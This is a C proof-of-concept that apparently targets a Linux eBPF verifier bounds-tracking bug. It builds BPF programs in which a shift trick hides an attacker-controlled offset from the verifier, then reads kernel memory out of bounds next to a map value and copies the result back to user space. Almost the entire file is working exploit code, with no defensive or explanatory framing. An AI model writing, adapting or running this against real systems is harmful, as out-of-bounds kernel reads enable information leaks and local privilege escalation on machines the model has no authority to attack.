#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>
#include <errno.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = BPF_MAP_TYPE_ARRAY, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(BPF_MAP_CREATE, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(BPF_MAP_UPDATE_ELEM, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(BPF_MAP_LOOKUP_ELEM, &a, sizeof(a));
}

char verifier_log[0x10000];

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {
        .prog_type = BPF_PROG_TYPE_SOCKET_FILTER,
        .insns = (uint64_t)p,
        .insn_cnt = n,
        .license = (uint64_t)"GPL",
        .log_level = 2,
        .log_size = sizeof(verifier_log),
        .log_buf = (uint64_t)verifier_log
    };
    int ret = bpf_(BPF_PROG_LOAD, &a, sizeof(a));
    if (ret < 0) {
        printf("BPF load failed: %s\n", strerror(errno));
        printf("Verifier log:\n%s\n", verifier_log);
    }
    return ret;
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(BPF_PROG_TEST_RUN, &a, sizeof(a));
}

// Simple test: just load map value and return it
int test_basic_prog() {
    int n = 0;
    struct bpf_insn p[64];

    // r1 = map_fd
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);

    // r2 = fp - 4 (key pointer)
    p[n++] = I(0x62, 10, 0, -4, 0);  // *(u32*)(fp-4) = 0
    p[n++] = I(0xbf, 2, 10, 0, 0);   // r2 = fp
    p[n++] = I(0x07, 2, 0, 0, -4);   // r2 -= 4

    // r0 = map_lookup_elem(r1, r2)
    p[n++] = I(0x85, 0, 0, 0, 1);

    // if (r0 == 0) goto exit
    int j1 = n;
    p[n++] = I(0x15, 0, 0, 0, 0);

    // r0 = *(u64*)(r0 + 0)
    p[n++] = I(0x79, 0, 0, 0, 0);

    int end = n;
    // exit
    p[n++] = I(0x95, 0, 0, 0, 0);

    p[j1].off = end - j1 - 1;

    printf("Loading basic test prog (%d insns)...\n", n);
    return prog_l(p, n);
}

// Test the shift-based OOB technique
int test_oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];

    // Setup: store key=0 on stack
    p[n++] = I(0x62, 10, 0, -4, 0);     // *(u32*)(fp-4) = 0

    // r1 = map_fd (BPF_LD_MAP_FD)
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);

    // r2 = fp - 4
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);

    // r0 = map_lookup_elem(r1, r2)
    p[n++] = I(0x85, 0, 0, 0, 1);

    // if (r0 == 0) goto end
    int j1 = n;
    p[n++] = I(0x15, 0, 0, 0, 0);

    // r6 = r0 (save map value ptr)
    p[n++] = I(0xbf, 6, 0, 0, 0);

    // r7 = *(u64*)(r6 + 0) - load control value from map
    p[n++] = I(0x79, 7, 6, 0, 0);

    // r7 &= 0x3F - verifier thinks r7 in [0, 63]
    p[n++] = I(0x57, 7, 0, 0, 0x3F);

    // r8 = 1
    p[n++] = I(0xb7, 8, 0, 0, 1);

    // r8 <<= r7 - due to bug, verifier computes bounds for non-const shift
    // Runtime: r8 = 1 << 63 = 0x8000000000000000
    // Verifier thinks: r8 in [1, 2^63] but may miscalculate
    p[n++] = I(0x6f, 8, 7, 0, 0);

    // r9 = 63
    p[n++] = I(0xb7, 9, 0, 0, 63);

    // r8 s>>= r9 - arithmetic right shift by 63
    // Runtime: 0x8000000000000000 >>a 63 = 0xFFFFFFFFFFFFFFFF
    p[n++] = I(0xcf, 8, 9, 0, 0);

    // Now construct the offset in r1
    // r1 = low 32 bits of off
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    // r2 = high 32 bits of off
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    // r2 <<= 32
    p[n++] = I(0x67, 2, 0, 0, 32);
    // r1 |= r2 - r1 = full 64-bit offset
    p[n++] = I(0x4f, 1, 2, 0, 0);

    // r8 &= r1 - mask offset with our 0xFFFFFFFF... value
    // Runtime: r8 = off (since r8 was all 1s)
    // Verifier: may think r8 is bounded
    p[n++] = I(0x5f, 8, 1, 0, 0);

    // r6 += r8 - add offset to map value pointer (OOB!)
    p[n++] = I(0x0f, 6, 8, 0, 0);

    // r7 = *(u64*)(r6 + 0) - OOB read!
    p[n++] = I(0x79, 7, 6, 0, 0);

    // Store result back to map for retrieval
    // r1 = map_fd
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    // r2 = fp - 4
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    // r0 = map_lookup_elem
    p[n++] = I(0x85, 0, 0, 0, 1);

    int j2 = n;
    p[n++] = I(0x15, 0, 0, 0, 0);

    // *(u64*)(r0 + 8) = r7 - store OOB read result
    p[n++] = I(0x7b, 0, 7, 8, 0);

    int end = n;
    // r0 = 0; exit
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);

    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;

    printf("Loading OOB read prog (%d insns) for offset %ld...\n", n, off);
    return prog_l(p, n);
}

int main() {
    setbuf(stdout, NULL);
    printf("=== BPF Verifier Bypass Test ===\n");

    mfd = map_c();
    if (mfd < 0) {
        printf("Map creation failed: %s\n", strerror(errno));
        return 1;
    }
    printf("Map FD: %d\n", mfd);

    // Test 1: Basic map access
    int fd1 = test_basic_prog();
    if (fd1 < 0) {
        printf("Basic prog FAILED\n");
    } else {
        printf("Basic prog OK (fd=%d)\n", fd1);
        close(fd1);
    }

    // Test 2: OOB read with offset 0 (should be in-bounds)
    uint32_t k = 0;
    uint64_t v[32] = {0};
    v[0] = 63;  // Control value for shift
    map_u(&k, v);

    int fd2 = test_oob_read_prog(0);
    if (fd2 < 0) {
        printf("OOB prog (off=0) FAILED - verifier rejected\n");
    } else {
        printf("OOB prog (off=0) LOADED (fd=%d)\n", fd2);
        prog_r(fd2);
        map_l(&k, v);
        printf("Result at offset 0: 0x%lx\n", v[1]);
        close(fd2);
    }

    // Test 3: OOB read with negative offset
    v[0] = 63;
    v[1] = 0;
    map_u(&k, v);

    int fd3 = test_oob_read_prog(-8);
    if (fd3 < 0) {
        printf("OOB prog (off=-8) FAILED - verifier rejected\n");
    } else {
        printf("OOB prog (off=-8) LOADED (fd=%d)\n", fd3);
        prog_r(fd3);
        map_l(&k, v);
        printf("Result at offset -8: 0x%lx\n", v[1]);
        close(fd3);
    }

    printf("\n=== Done ===\n");
    return 0;
}
